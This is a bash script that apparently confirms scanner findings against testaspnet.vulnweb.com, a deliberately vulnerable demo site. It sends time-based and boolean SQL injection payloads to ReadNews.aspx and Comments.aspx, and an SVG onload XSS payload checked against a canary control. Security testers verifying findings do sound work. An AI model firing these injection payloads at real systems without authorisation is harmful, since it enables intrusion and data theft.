#!/bin/bash
T=http://testaspnet.vulnweb.com

echo "=== 0. SCAN STATE ==="
ps -eo pid,etime,rss,cmd | grep -E 'wvsc /scan' | grep -v grep | head -2
echo "status_size=$(stat -c%s /home/acunetix/ax-scan/status.json 2>/dev/null)"

echo
echo "=== 1. TIME-BASED SQLi: ReadNews.aspx?id (Acunetix claim) ==="
echo "-- baseline x3 (no delay) --"
for i in 1 2 3; do
  curl -s -o /dev/null -w "  plain      %{time_total}s\n" -m 30 "$T/ReadNews.aspx?id=1"
done
echo "-- WAITFOR DELAY 3s x2 --"
for i in 1 2; do
  curl -s -o /dev/null -w "  delay 3s   %{time_total}s\n" -m 40 -G \
    --data-urlencode "NewsAd=ads/def.html" --data-urlencode "id=-1; waitfor delay '0:0:3' -- " "$T/ReadNews.aspx"
done
echo "-- WAITFOR DELAY 6s x2 --"
for i in 1 2; do
  curl -s -o /dev/null -w "  delay 6s   %{time_total}s\n" -m 60 -G \
    --data-urlencode "NewsAd=ads/def.html" --data-urlencode "id=-1; waitfor delay '0:0:6' -- " "$T/ReadNews.aspx"
done

echo
echo "=== 2. BOOLEAN SQLi: Comments.aspx?id (Acunetix claim) ==="
for p in "1" "1 AND 1=1" "1 AND 1=2" "-1 OR 3*2*1=6 AND 698=698 -- " "-1 OR 3*2*0=6 AND 698=698 -- "; do
  code=$(curl -s -o /tmp/c.html -w '%{http_code}' -m 25 -G --data-urlencode "id=$p" "$T/Comments.aspx")
  printf "  %-42s http=%s bytes=%s\n" "$p" "$code" "$(stat -c%s /tmp/c.html)"
done

echo
echo "=== 3. XSS: ReadNews.aspx NewsAd (Acunetix claim) ==="
PAYLOAD='<svg/onload=alert(1)>'
curl -s -o /tmp/x.html -m 25 -G --data-urlencode "NewsAd=$PAYLOAD" "$T/ReadNews.aspx"
echo "  payload in body: $(grep -c 'onload' /tmp/x.html)"
echo "  payload verbatim: $(grep -c 'svg/onload=alert(1)' /tmp/x.html)"
echo "  iframe src context: $(grep -o -m2 'iframe[^>]\{0,90\}' /tmp/x.html | head -2)"
echo "  -- control: canary only --"
curl -s -o /tmp/x2.html -m 25 -G --data-urlencode "NewsAd=csq7z9canary" "$T/ReadNews.aspx"
echo "  canary in body: $(grep -c 'csq7z9canary' /tmp/x2.html)"
grep -o -m2 'csq7z9canary[^<]\{0,40\}' /tmp/x2.html | head -2
